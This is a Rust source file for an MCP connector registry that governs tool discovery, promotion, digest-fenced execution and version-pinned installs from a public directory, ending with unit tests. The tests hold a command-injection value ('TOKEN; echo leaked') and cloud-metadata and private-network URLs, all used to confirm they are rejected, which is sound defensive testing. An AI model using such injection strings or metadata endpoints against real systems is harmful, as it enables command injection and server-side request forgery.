        "authored_mcp_connector_tools_discovered",
        "mcp_connector",
        &connector.id.to_string(),
        json!({
            "connector_key": connector_key,
            "discovered": recorded,
            "governance_state": "unvetted",
        }),
        &governance,
    )
    .await?;

    let rows = sqlx::query_as::<_, McpConnectorToolRow>(
        r#"SELECT id, connector_id, tool_name, tool_key, display_name, description,
                  governance_state, effect_class, promoted_by, discovered_at::text
             FROM company_mcp_connector_tools
            WHERE company_id = $1 AND connector_id = $2
            ORDER BY lower(tool_name)"#,
    )
    .bind(company_id)
    .bind(connector.id)
    .fetch_all(&mut *tx)
    .await
    .map_err(|e| db_err("mcp registry", e))?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    Ok(Json(json!({
        "connector_key": connector_key,
        "discovered": recorded,
        "truncated": discovered.len() >= DISCOVERY_MAX_TOOLS,
        "tools": rows.iter().map(public_tool).collect::<Vec<_>>(),
        "note": "Discovered tools are unvetted and propose-only until an operator promotes them.",
    })))
}

async fn promote_registry_tool(
    State(st): State<ConsoleState>,
    Path((company_id, connector_key, tool_name)): Path<(Uuid, String, String)>,
    headers: HeaderMap,
    Json(body): Json<PromoteToolBody>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;
    let connector_key = normalized_key(&connector_key);
    let governance_state = normalized_key(&body.governance_state);
    if !matches!(
        governance_state.as_str(),
        "promoted" | "blocked" | "unvetted"
    ) {
        return Err(bad_request(
            "governance_state must be promoted, blocked, or unvetted",
        ));
    }
    let effect_class = match governance_state.as_str() {
        // Promotion is what widens the effect class; the operator says how far.
        "promoted" => body
            .effect_class
            .as_deref()
            .map(normalized_key)
            .unwrap_or_else(|| "read_only".to_string()),
        // Anything not promoted is propose-only by construction.
        _ => "propose_only".to_string(),
    };
    if !matches!(
        effect_class.as_str(),
        "propose_only" | "read_only" | "effectful"
    ) {
        return Err(bad_request(
            "effect_class must be propose_only, read_only, or effectful",
        ));
    }

    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (actor, governance) = super::tool_catalog::require_governed_principal_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;

    let connector = sqlx::query_as::<_, McpConnectorRow>(&format!(
        "SELECT {CONNECTOR_COLUMNS} FROM company_mcp_connectors
          WHERE company_id=$1 AND connector_key=$2 FOR SHARE"
    ))
    .bind(company_id)
    .bind(&connector_key)
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp registry", e))?
    .ok_or_else(|| not_found("company MCP connector not found"))?;
    if connector.trust_state != "trusted" || connector.connection_state != "connected" {
        return Err((
            StatusCode::CONFLICT,
            Json(json!({
                "error":"connector must be trusted and connected before tool governance can change",
                "trust_state":connector.trust_state,
                "connection_state":connector.connection_state,
            })),
        ));
    }

    let promoted = governance_state == "promoted";
    let row = sqlx::query_as::<_, McpConnectorToolRow>(
        r#"UPDATE company_mcp_connector_tools AS t
              SET governance_state = $3,
                  effect_class     = $4,
                  promoted_by      = CASE WHEN $3 = 'promoted' THEN $5 ELSE NULL END,
                  promoted_at      = CASE WHEN $3 = 'promoted' THEN now() ELSE NULL END,
                  updated_at       = now()
             FROM company_mcp_connectors AS c
            WHERE t.company_id = $1
              AND t.connector_id = c.id
              AND c.connector_key = $2
              AND t.tool_name = $6
        RETURNING t.id, t.connector_id, t.tool_name, t.tool_key, t.display_name,
                  t.description, t.governance_state, t.effect_class, t.promoted_by,
                  t.discovered_at::text"#,
    )
    .bind(company_id)
    .bind(&connector_key)
    .bind(&governance_state)
    .bind(&effect_class)
    .bind(&actor)
    .bind(tool_name.trim())
    .fetch_optional(&mut *tx)
    .await
    .map_err(|e| db_err("mcp registry", e))?;

    let Some(row) = row else {
        return Err(not_found(
            "no discovered tool with that name on that connector",
        ));
    };

    let source_id: Uuid = sqlx::query_scalar(
        r#"INSERT INTO company_tool_sources
              (company_id,kind,name,source_url,auth,config,status)
           VALUES($1,'mcp',$2,$3,'{}'::jsonb,$4::jsonb,'active')
           ON CONFLICT(company_id,name) DO UPDATE SET
             kind='mcp',source_url=EXCLUDED.source_url,config=EXCLUDED.config,
             status='active',updated_at=now()
           RETURNING id"#,
    )
    .bind(company_id)
    .bind(&connector_key)
    .bind(connector.endpoint_url.as_deref())
    .bind(SqlxJson(json!({
        "adapter":"registry_mcp",
        "connector_id":connector.id,
        "source_digest":connector.source_digest,
        "protocol_version":connector.protocol_version,
        "transport":connector.transport,
    })))
    .fetch_one(&mut *tx)
    .await
    .map_err(|e| db_err("mcp tool source", e))?;

    if promoted {
        let inserted = sqlx::query(
            r#"INSERT INTO company_tool_catalog
                  (company_id,source_id,tool_key,display_name,description,schema,meta,active)
               SELECT $1,$2,tool_key,display_name,description,input_schema,$4::jsonb,TRUE
                 FROM company_mcp_connector_tools WHERE id=$3
               ON CONFLICT(company_id,tool_key) DO UPDATE SET
                 source_id=EXCLUDED.source_id,display_name=EXCLUDED.display_name,
                 description=EXCLUDED.description,schema=EXCLUDED.schema,
                 meta=EXCLUDED.meta,active=TRUE,updated_at=now()
               WHERE company_tool_catalog.source_id=EXCLUDED.source_id"#,
        )
        .bind(company_id)
        .bind(source_id)
        .bind(row.id)
        .bind(SqlxJson(json!({
            "source_kind":"registry_mcp",
            "source_id":source_id,
            "source_ref":connector.id,
            "connector_id":connector.id,
            "connector_key":connector.connector_key,
            "provider_key":connector.provider_key,
            "mcp_tool_name":row.tool_name,
            "effect_class":effect_class,
            "source_digest":connector.source_digest,
            "protocol_version":connector.protocol_version,
        })))
        .execute(&mut *tx)
        .await
        .map_err(|e| db_err("mcp tool catalog", e))?;
        if inserted.rows_affected() != 1 {
            return Err(conflict("tool key is owned by another tool source"));
        }
    } else {
        sqlx::query(
            "UPDATE company_tool_catalog SET active=FALSE,updated_at=now()
              WHERE company_id=$1 AND source_id=$2 AND tool_key=$3",
        )
        .bind(company_id)
        .bind(source_id)
        .bind(&row.tool_key)
        .execute(&mut *tx)
        .await
        .map_err(|e| db_err("mcp tool catalog", e))?;
    }

    super::tool_catalog::record_governed_receipt_tx(
        &mut tx,
        company_id,
        &actor,
        if promoted {
            "authored_mcp_tool_promoted"
        } else {
            "authored_mcp_tool_demoted"
        },
        "mcp_connector_tool",
        &row.id.to_string(),
        json!({
            "connector_key": connector_key,
            "tool_name": row.tool_name,
            "governance_state": governance_state,
            "effect_class": effect_class,
        }),
        &governance,
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    Ok(Json(json!({ "tool": public_tool(&row) })))
}

/// Admission for one discovered MCP tool at execution time.
///
/// The registry is not advice. A tool that no operator promoted is refused
/// here, by name, before anything reaches the server that advertised it.
///
/// # Errors
///
/// Database failures propagate; an unvetted or blocked tool returns the
/// refusal reason for the caller to ledger.
pub(crate) async fn refuse_unpromoted_tool(
    pool: &sqlx::PgPool,
    company_id: Uuid,
    tool_key: &str,
) -> Result<Option<String>, sqlx::Error> {
    let row: Option<(String, String)> = sqlx::query_as(
        "SELECT governance_state, tool_name
           FROM company_mcp_connector_tools
          WHERE company_id = $1 AND tool_key = $2",
    )
    .bind(company_id)
    .bind(tool_key)
    .fetch_optional(pool)
    .await?;
    Ok(match row {
        None => None,
        Some((state, _)) if state == "promoted" => None,
        Some((state, tool_name)) => Some(format!(
            "MCP tool `{tool_name}` is {state}: discovered tools stay propose-only until an operator promotes them"
        )),
    })
}

/// Dispatch a promoted registry tool through the exact trusted connector row
/// that produced it.  Catalog metadata names the row, but the row is re-read
/// and source-digest fenced immediately before the external call.
pub(crate) async fn execute_prepared_registry_tool(
    pool: &sqlx::PgPool,
    prepared: &super::governed_effect::PreparedGovernedEffect,
    args: Value,
    _flow: Value,
    request: &super::integration_executor::ExecutorRequest,
) -> Result<(StatusCode, Json<Value>), (StatusCode, Json<Value>)> {
    let connector_id = match prepared
        .catalog_meta
        .get("connector_id")
        .and_then(Value::as_str)
        .and_then(|value| Uuid::parse_str(value).ok())
    {
        Some(connector_id) => connector_id,
        None => {
            let message = "registry MCP catalog entry has no connector identity";
            super::integration_executor::reject_prepared_effect(pool, prepared, message).await?;
            return Err(bad_request(message));
        }
    };
    let expected_digest = match prepared
        .catalog_meta
        .get("source_digest")
        .and_then(Value::as_str)
    {
        Some(digest) => digest.to_owned(),
        None => {
            let message = "registry MCP catalog entry has no source digest";
            super::integration_executor::reject_prepared_effect(pool, prepared, message).await?;
            return Err(bad_request(message));
        }
    };
    let connector = match sqlx::query_as::<_, McpConnectorRow>(&format!(
        "SELECT {CONNECTOR_COLUMNS} FROM company_mcp_connectors
          WHERE company_id=$1 AND id=$2"
    ))
    .bind(prepared.company_id)
    .bind(connector_id)
    .fetch_optional(pool)
    .await
    {
        Ok(Some(connector)) => connector,
        Ok(None) => {
            let message = "registry MCP connector no longer exists";
            super::integration_executor::reject_prepared_effect(pool, prepared, message).await?;
            return Err(not_found(message));
        }
        Err(error) => {
            let response = db_err("registry MCP dispatch", error);
            super::integration_executor::reject_prepared_effect(
                pool,
                prepared,
                "registry MCP connector lookup failed",
            )
            .await?;
            return Err(response);
        }
    };
    if connector.trust_state != "trusted"
        || connector.connection_state != "connected"
        || connector.source_digest.as_deref() != Some(expected_digest.as_str())
    {
        let message = "registry MCP connector trust, connection, or source digest changed";
        super::integration_executor::reject_prepared_effect(pool, prepared, message).await?;
        return Err((
            StatusCode::CONFLICT,
            Json(json!({"error":message,"reason_code":"mcp_connector_fence_changed"})),
        ));
    }
    let remote_name = match prepared
        .catalog_meta
        .get("mcp_tool_name")
        .and_then(Value::as_str)
    {
        Some(remote_name) => remote_name,
        None => {
            let message = "registry MCP catalog entry has no remote tool name";
            super::integration_executor::reject_prepared_effect(pool, prepared, message).await?;
            return Err(bad_request(message));
        }
    };
    let arguments = match args {
        Value::Object(arguments) => arguments,
        Value::Null => serde_json::Map::new(),
        _ => {
            let message = "MCP tool arguments must be a JSON object";
            super::integration_executor::reject_prepared_effect(pool, prepared, message).await?;
            return Err((StatusCode::BAD_REQUEST, Json(json!({"error":message}))));
        }
    };
    // The server's own `inputSchema` (captured at discovery, fenced by the
    // connector digest above) is the argument contract. Model-authored
    // arguments that do not fit it are refused here, before the external call.
    let input_schema: Option<Value> = match sqlx::query_scalar(
        "SELECT input_schema FROM company_mcp_connector_tools
          WHERE company_id=$1 AND connector_id=$2 AND tool_name=$3",
    )
    .bind(prepared.company_id)
    .bind(connector.id)
    .bind(remote_name)
    .fetch_optional(pool)
    .await
    {
        Ok(schema) => schema,
        Err(error) => {
            let response = db_err("registry MCP input schema", error);
            super::integration_executor::reject_prepared_effect(
                pool,
                prepared,
                "registry MCP input schema lookup failed",
            )
            .await?;
            return Err(response);
        }
    };
    if let Some(schema) = input_schema.filter(|schema| schema.is_object()) {
        if let Err(mismatch) = crate::tools::registry::validate_structured_output(
            &schema,
            &Value::Object(arguments.clone()),
            "$",
        ) {
            let message =
                format!("MCP tool arguments do not match the tool's inputSchema: {mismatch}");
            super::integration_executor::reject_prepared_effect(pool, prepared, &message).await?;
            return Err((
                StatusCode::BAD_REQUEST,
                Json(json!({
                    "error": message,
                    "reason_code": "mcp_tool_arguments_schema_mismatch",
                })),
            ));
        }
    }
    let session = match open_registry_session(pool, prepared.company_id, &connector).await {
        Ok(session) => session,
        Err(response) => {
            super::integration_executor::reject_prepared_effect(
                pool,
                prepared,
                "registry MCP session could not be opened",
            )
            .await?;
            return Err(response);
        }
    };
    let call = session.caller.call_tool(remote_name, arguments).await;
    let result = match call {
        Ok(result) => result,
        Err(message) => {
            remove_registry_session(&(prepared.company_id, connector.id)).await;
            return super::integration_executor::settle_terminal(
                pool,
                prepared,
                request,
                super::integration_executor::TerminalOutcome::registry_transport_failure(message),
            )
            .await;
        }
    };
    let public_result = json!({
        "content":result.content,
        "structuredContent":result.structured_content,
        "isError":result.is_error,
    });
    super::integration_executor::settle_terminal(
        pool,
        prepared,
        request,
        super::integration_executor::TerminalOutcome::registry_result(
            public_result,
            result.is_error.then_some(result.text),
        ),
    )
    .await
}

/// One published server as the directory presents it.
///
/// Normalized from the registry's own shape so the desktop never has to know
/// whether a server publishes a remote endpoint or an installable package.
#[derive(Debug, Clone)]
struct DirectoryEntry {
    /// The registry's namespaced identifier — the only thing a client sends
    /// back to install, so the server always resolves the connection details
    /// itself.
    registry_name: String,
    title: String,
    description: String,
    version: String,
    transport: String,
    endpoint_url: Option<String>,
    command: Option<String>,
    args: Vec<String>,
    source_digest: String,
}

fn directory_base() -> String {
    std::env::var("HSM_MCP_DIRECTORY_URL")
        .ok()
        .map(|value| value.trim().trim_end_matches('/').to_string())
        .filter(|value| !value.is_empty())
        .unwrap_or_else(|| DIRECTORY_DEFAULT_BASE.to_string())
}

/// Maps one registry record to a catalog-ready entry.
///
/// A remote endpoint wins when a server publishes both: it needs nothing
/// installed locally. An npm or PyPI package becomes the stdio spawn the
/// ecosystem already uses for it. A record with neither is not connectable and
/// is dropped rather than shown as a broken card.
fn directory_entry_from(record: &Value) -> Option<DirectoryEntry> {
    let server = record.get("server")?;
    let registry_name = server.get("name")?.as_str()?.trim().to_string();
    if registry_name.is_empty() {
        return None;
    }
    let title = server
        .get("title")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .unwrap_or(registry_name.as_str())
        .to_string();
    let description = server
        .get("description")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .chars()
        .take(400)
        .collect::<String>();
    let version = server
        .get("version")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|value| !value.is_empty())?
        .to_string();

    let remote = server
        .get("remotes")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .find(|remote| remote.get("type").and_then(Value::as_str) == Some("streamable-http"))
        .and_then(|remote| remote.get("url").and_then(Value::as_str))
        .map(str::to_string);
    if let Some(url) = remote {
        if validate_registry_endpoint(&url).is_err() {
            return None;
        }
        let source_digest = source_descriptor_digest(
            Some(&registry_name),
            Some(&version),
            "http",
            Some(&url),
            None,
            &[],
            &[],
        );
        return Some(DirectoryEntry {
            registry_name,
            title,
            description,
            version,
            transport: "http".to_string(),
            endpoint_url: Some(url),
            command: None,
            args: Vec::new(),
            source_digest,
        });
    }

    let package = server
        .get("packages")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .find(|package| {
            matches!(
                package.get("registryType").and_then(Value::as_str),
                Some("npm") | Some("pypi")
            )
        })?;
    let identifier = package.get("identifier")?.as_str()?.trim();
    if identifier.is_empty() {
        return None;
    }
    // `npx -y <pkg>` and `uvx <pkg>` are the ecosystem's own launch lines, and
    // both keep the executable separate from its arguments — nothing here is
    // ever handed to a shell.
    let (command, pinned_identifier) = match package.get("registryType").and_then(Value::as_str) {
        Some("npm") => ("npx", pin_npm_identifier(identifier, &version)?),
        _ => ("uvx", pin_pypi_identifier(identifier, &version)?),
    };
    let args = if command == "npx" {
        vec!["-y".to_string(), pinned_identifier]
    } else {
        vec![pinned_identifier]
    };
    validate_stdio_command(command).ok()?;
    validate_stdio_args(&args).ok()?;
    let source_digest = source_descriptor_digest(
        Some(&registry_name),
        Some(&version),
        "stdio",
        None,
        Some(command),
        &args,
        &[],
    );
    Some(DirectoryEntry {
        registry_name,
        title,
        description,
        version,
        transport: "stdio".to_string(),
        endpoint_url: None,
        command: Some(command.to_string()),
        args,
        source_digest,
    })
}

fn pin_npm_identifier(identifier: &str, version: &str) -> Option<String> {
    if version.is_empty() || version.chars().any(char::is_whitespace) {
        return None;
    }
    let already_pinned = if identifier.starts_with('@') {
        identifier
            .rfind('@')
            .is_some_and(|index| index > identifier.find('/').unwrap_or(identifier.len()))
    } else {
        identifier.contains('@')
    };
    Some(if already_pinned {
        identifier.to_string()
    } else {
        format!("{identifier}@{version}")
    })
}

fn pin_pypi_identifier(identifier: &str, version: &str) -> Option<String> {
    if version.is_empty() || version.chars().any(char::is_whitespace) {
        return None;
    }
    Some(if identifier.contains("==") {
        identifier.to_string()
    } else {
        format!("{identifier}=={version}")
    })
}

/// Queries the published directory.
///
/// # Errors
///
/// Transport, timeout, or malformed-registry failures.
async fn fetch_directory(query: Option<&str>) -> Result<Vec<DirectoryEntry>, String> {
    let mut url = format!(
        "{}/v0/servers?limit={DIRECTORY_PAGE_SIZE}",
        directory_base()
    );
    if let Some(query) = query.map(str::trim).filter(|value| !value.is_empty()) {
        url.push_str("&search=");
        url.push_str(&urlencoding::encode(query));
    }
    let resolution = enforce_registry_endpoint_policy(&url).await?;
    let client = crate::tools::security::client_for_vetted_endpoint(
        &resolution,
        &registry_endpoint_profile(),
        std::time::Duration::from_secs(DIRECTORY_TIMEOUT_SECS),
    )?;
    let response = client
        .get(&url)
        .send()
        .await
        .map_err(|error| format!("MCP directory is unreachable: {error}"))?;
    if !response.status().is_success() {
        return Err(format!(
            "MCP directory returned HTTP {}",
            response.status().as_u16()
        ));
    }
    let body: Value = response
        .json()
        .await
        .map_err(|error| format!("MCP directory returned invalid JSON: {error}"))?;
    let records = body
        .get("servers")
        .and_then(Value::as_array)
        .ok_or_else(|| "MCP directory returned no server list".to_string())?;

    // The registry lists every published version; a directory shows each
    // server once, at whatever version it last published.
    let mut seen = std::collections::HashSet::new();
    let mut entries = Vec::new();
    for record in records {
        if let Some(entry) = directory_entry_from(record) {
            if seen.insert(entry.registry_name.clone()) {
                entries.push(entry);
            }
        }
    }
    Ok(entries)
}

/// A registry name is not a connector key; this derives one that the catalog's
/// own constraint accepts.
fn connector_key_from_registry_name(registry_name: &str) -> String {
    let (namespace, tail) = registry_name
        .rsplit_once('/')
        .unwrap_or(("", registry_name));
    let tail = tail.to_ascii_lowercase();
    // Half the registry publishes under `<vendor>/mcp`, so the tail alone
    // collides on the very second install. A generic tail borrows the vendor
    // from its namespace: `com.notion/mcp` becomes `notion_mcp`.
    let tail = if matches!(
        tail.as_str(),
        "mcp" | "server" | "mcp-server" | "mcp_server" | "main"
    ) {
        let vendor = namespace
            .rsplit('.')
            .next()
            .unwrap_or(namespace)
            .to_ascii_lowercase();
        if vendor.is_empty() {
            tail
        } else {
            format!("{vendor}_{tail}")
        }
    } else {
        tail
    };
    let sanitized: String = tail
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '_' || c == '-' {
                c
            } else {
                '_'
            }
        })
        .collect();
    let trimmed = sanitized.trim_matches('_').to_string();
    let key = if trimmed.is_empty() {
        "mcp_server".to_string()
    } else {
        trimmed
    };
    key.chars().take(64).collect()
}

#[derive(Debug, Deserialize)]
struct DirectoryQuery {
    #[serde(default)]
    q: Option<String>,
}

/// Searches the published directory and marks what this company already has.
async fn search_directory(
    State(st): State<ConsoleState>,
    Path(company_id): Path<Uuid>,
    Query(params): Query<DirectoryQuery>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;
    // This route leaves the process, so it is authenticated even though it
    // writes nothing: an unauthenticated caller must not be able to make this
    // runtime dial the directory.
    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::tool_catalog::require_governed_principal_read_only_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    let entries = fetch_directory(params.q.as_deref())
        .await
        .map_err(|error| (StatusCode::BAD_GATEWAY, Json(json!({ "error": error }))))?;

    let installed: Vec<String> = sqlx::query_scalar(
        "SELECT connector_key FROM company_mcp_connectors WHERE company_id = $1",
    )
    .bind(company_id)
    .fetch_all(pool)
    .await
    .map_err(|e| db_err("mcp registry", e))?;

    let results = entries
        .iter()
        .map(|entry| {
            let key = connector_key_from_registry_name(&entry.registry_name);
            json!({
                "registry_name": entry.registry_name,
                "connector_key": key,
                "title": entry.title,
                "description": entry.description,
                "version": entry.version,
                "transport": entry.transport,
                "endpoint_url": entry.endpoint_url,
                "command": entry.command,
                "args": entry.args,
                "source_digest": entry.source_digest,
                "installed": installed.contains(&key),
            })
        })
        .collect::<Vec<_>>();

    Ok(Json(json!({
        "directory": directory_base(),
        "query": params.q,
        "results": results,
    })))
}

#[derive(Debug, Deserialize)]
struct InstallDirectoryBody {
    /// The registry identifier. Connection details are resolved server-side
    /// from the directory, never accepted from the caller.
    registry_name: String,
    #[serde(default)]
    connector_key: Option<String>,
    #[serde(default)]
    credential_ref: Option<String>,
    #[serde(default)]
    protocol_version: Option<String>,
}

/// Installs one directory entry as a company connector.
///
/// The caller sends an identifier and nothing else that decides where this
/// runtime will connect: the endpoint or command comes from the directory
/// record the server fetches itself.
async fn install_from_directory(
    State(st): State<ConsoleState>,
    Path(company_id): Path<Uuid>,
    headers: HeaderMap,
    Json(body): Json<InstallDirectoryBody>,
) -> Result<(StatusCode, Json<Value>), (StatusCode, Json<Value>)> {
    let Some(ref pool) = st.company_db else {
        return Err(no_db());
    };
    verify_company(pool, company_id).await?;
    let registry_name = body.registry_name.trim().to_string();
    if registry_name.is_empty() {
        return Err(bad_request("registry_name is required"));
    }

    // Admit before the outbound lookup.
    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (actor, _) = super::tool_catalog::require_governed_principal_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    let entries = fetch_directory(Some(&registry_name))
        .await
        .map_err(|error| (StatusCode::BAD_GATEWAY, Json(json!({ "error": error }))))?;
    let Some(entry) = entries
        .into_iter()
        .find(|entry| entry.registry_name == registry_name)
    else {
        return Err(not_found(
            "that server is not in the directory, or publishes no connectable transport",
        ));
    };
    if entry.transport == "stdio" {
        let command = entry
            .command
            .as_deref()
            .ok_or_else(|| bad_request("directory stdio entry has no command"))?;
        require_stdio_launch_allowed(command, &entry.args)?;
    }

    let connector_key = body
        .connector_key
        .as_deref()
        .map(normalized_key)
        .filter(|key| !key.is_empty())
        .unwrap_or_else(|| connector_key_from_registry_name(&entry.registry_name));
    let credential_ref = body
        .credential_ref
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .map(str::to_string);
    if let Some(ref reference) = credential_ref {
        validate_env_ref_name(reference).map_err(|error| bad_request(&error))?;
    }
    let auth_mode = if credential_ref.is_some() && entry.transport == "http" {
        "bearer"
    } else {
        "none"
    };
    let env_refs: Vec<String> = if entry.transport == "stdio" {
        credential_ref.iter().cloned().collect()
    } else {
        Vec::new()
    };
    // A credential turns into an env_ref for a stdio server, so the installed
    // row's digest must cover it; the directory's advertised digest does not.
    let source_digest = if env_refs.is_empty() {
        entry.source_digest.clone()
    } else {
        source_descriptor_digest(
            Some(&entry.registry_name),
            Some(&entry.version),
            &entry.transport,
            entry.endpoint_url.as_deref(),
            entry.command.as_deref(),
            &entry.args,
            &env_refs,
        )
    };
    let protocol_version = body
        .protocol_version
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .map(str::to_string);
    let auth_state = if auth_mode == "none" {
        "not_required"
    } else {
        "pending"
    };

    let mut tx = pool.begin().await.map_err(|e| db_err("mcp registry", e))?;
    super::http_api::lock_mutation_authority_tx(
        &mut tx,
        company_id,
        super::work_package_governance::SCOPE_CONNECTORS,
    )
    .await?;
    let (_, governance) = super::tool_catalog::require_governed_principal_revalidation_tx(
        &mut tx,
        company_id,
        &headers,
        "company_os:connectors",
    )
    .await?;

    let notes = format!(
        "{} · installed from {} ({})",
        entry.description,
        directory_base(),
        entry.registry_name
    );
    let row = sqlx::query_as::<_, McpConnectorRow>(&format!(
        "INSERT INTO company_mcp_connectors
            (company_id, connector_key, label, category, provider_key, auth_mode,
             native_runtime, trigger_kinds, endpoint_url, credential_ref, scopes,
             notes, builtin, created_by, transport, command, args, env_refs,
             protocol_version, registry_name, source_version, source_digest,
             trust_state, auth_state, connection_state)
         VALUES ($1,$2,$3,'directory',$4,$5,'mcp',ARRAY['manual']::TEXT[],$6,$7,
                 ARRAY[]::TEXT[],$8,FALSE,$9,$10,$11,$12,$13,$14,$15,$16,$17,
                 'untrusted',$18,'installed')
         RETURNING {CONNECTOR_COLUMNS}"
    ))
    .bind(company_id)
    .bind(&connector_key)
    .bind(entry.title.chars().take(200).collect::<String>())
    .bind(&connector_key)
    .bind(auth_mode)
    .bind(entry.endpoint_url.as_deref())
    .bind(credential_ref.as_deref())
    .bind(notes.chars().take(1900).collect::<String>())
    .bind(&actor)
    .bind(&entry.transport)
    .bind(entry.command.as_deref())
    .bind(&entry.args)
    .bind(&env_refs)
    .bind(protocol_version.as_deref())
    .bind(&entry.registry_name)
    .bind(&entry.version)
    .bind(&source_digest)
    .bind(auth_state)
    .fetch_one(&mut *tx)
    .await
    .map_err(|e| {
        if let sqlx::Error::Database(ref database) = e {
            if database.constraint().is_some_and(|c| c.contains("key_idx")) {
                return conflict("a connector with that key is already installed");
            }
        }
        db_err("mcp registry", e)
    })?;

    super::tool_catalog::record_governed_receipt_tx(
        &mut tx,
        company_id,
        &actor,
        "authored_mcp_connector_installed_from_directory",
        "mcp_connector",
        &row.id.to_string(),
        json!({
            "registry_name": entry.registry_name,
            "connector_key": connector_key,
            "transport": entry.transport,
            "directory": directory_base(),
            "source_version": entry.version,
            "source_digest": source_digest,
            "trust_state": "untrusted",
        }),
        &governance,
    )
    .await?;
    tx.commit().await.map_err(|e| db_err("mcp registry", e))?;

    Ok((
        StatusCode::CREATED,
        Json(json!({
            "connector": public_connector(&row),
            "note": "Installed inert. Trust the pinned source digest, authenticate, connect, then discover and promote tools.",
        })),
    ))
}

fn bad_request(message: &str) -> (StatusCode, Json<Value>) {
    (
        StatusCode::BAD_REQUEST,
        Json(json!({ "error": message.to_string() })),
    )
}

fn conflict(message: &str) -> (StatusCode, Json<Value>) {
    (
        StatusCode::CONFLICT,
        Json(json!({ "error": message.to_string() })),
    )
}

fn not_found(message: &str) -> (StatusCode, Json<Value>) {
    (
        StatusCode::NOT_FOUND,
        Json(json!({ "error": message.to_string() })),
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    struct CacheTestCaller;

    #[async_trait::async_trait]
    impl McpToolCaller for CacheTestCaller {
        async fn call_tool(
            &self,
            _remote_name: &str,
            _arguments: serde_json::Map<String, Value>,
        ) -> Result<hsm_agent_tools::mcp_protocol::McpToolCallResult, String> {
            Err("cache test caller is not callable".to_string())
        }
    }

    fn cache_test_session(source_digest: &str) -> RegistrySession {
        RegistrySession {
            protocol_version: REGISTRY_MCP_PROTOCOL_VERSION.to_string(),
            source_digest: source_digest.to_string(),
            tools: Vec::new(),
            caller: Arc::new(CacheTestCaller),
        }
    }

    #[test]
    fn registry_session_cache_is_bounded_and_expires_stale_entries() {
        let base = Instant::now();
        let mut cache = RegistrySessionCache::new(base);
        let first_key = (Uuid::new_v4(), Uuid::new_v4());
        cache.insert(first_key, cache_test_session("sha256:first"), base);
        for index in 0..(REGISTRY_SESSION_MAX_ENTRIES - 1) {
            cache.insert(
                (Uuid::new_v4(), Uuid::new_v4()),
                cache_test_session("sha256:stable"),
                base + Duration::from_secs(index as u64 + 1),
            );
        }
        let extra_key = (Uuid::new_v4(), Uuid::new_v4());
        cache.insert(
            extra_key,
            cache_test_session("sha256:extra"),
            base + REGISTRY_SESSION_SWEEP_INTERVAL + Duration::from_secs(1),
        );
        assert_eq!(cache.entries.len(), REGISTRY_SESSION_MAX_ENTRIES);
        assert!(cache
            .get(
                first_key,
                "sha256:first",
                base + REGISTRY_SESSION_SWEEP_INTERVAL + Duration::from_secs(1),
            )
            .is_none());

        let stale_key = (Uuid::new_v4(), Uuid::new_v4());
        cache.insert(stale_key, cache_test_session("sha256:stale"), base);
        assert!(cache
            .get(
                stale_key,
                "sha256:stale",
                base + REGISTRY_SESSION_TTL + Duration::from_secs(1),
            )
            .is_none());
    }

    #[test]
    fn credential_references_are_environment_names_only() {
        assert!(validate_env_ref_name("GITHUB_TOKEN").is_ok());
        assert!(validate_env_ref_name("1PASSWORD").is_err());
        assert!(validate_env_ref_name("sk-live-secret-value").is_err());
        assert!(validate_env_ref_name("TOKEN; echo leaked").is_err());
    }

    #[test]
    fn endpoint_guard_refuses_url_credentials_and_foreign_schemes() {
        assert!(validate_registry_endpoint("https://mcp.example.com/mcp").is_ok());
        assert!(validate_registry_endpoint("http://127.0.0.1:3849/mcp").is_err());
        assert!(validate_registry_endpoint("https://169.254.169.254/mcp").is_err());
        assert!(validate_registry_endpoint("https://10.0.0.8/mcp").is_err());
        assert!(validate_registry_endpoint("ftp://mcp.example.com/mcp").is_err());
        assert!(validate_registry_endpoint("https://user:secret@mcp.example.com/mcp").is_err());
        assert!(validate_registry_endpoint("not-a-url").is_err());
    }

    #[test]
    fn managed_endpoint_policy_can_narrow_public_origins() {
        let policy = crate::tools::security::OutboundTrustProfile::RegisteredMcp {
            allowed_origins: vec!["https://mcp.linear.app".into()],
            allow_private: false,
            allow_insecure_http: false,
        };
        assert!(
            crate::tools::security::validate_endpoint("https://mcp.linear.app/mcp", &policy)
                .is_ok()
        );
        assert!(
            crate::tools::security::validate_endpoint("https://mcp.example.com/mcp", &policy)
                .is_err()
        );
    }

    #[test]
    fn directory_packages_are_version_pinned_before_install() {
        assert_eq!(
            pin_npm_identifier("@acme/server", "1.2.3").as_deref(),
            Some("@acme/server@1.2.3")
        );
        assert_eq!(
            pin_pypi_identifier("acme-server", "1.2.3").as_deref(),
            Some("acme-server==1.2.3")
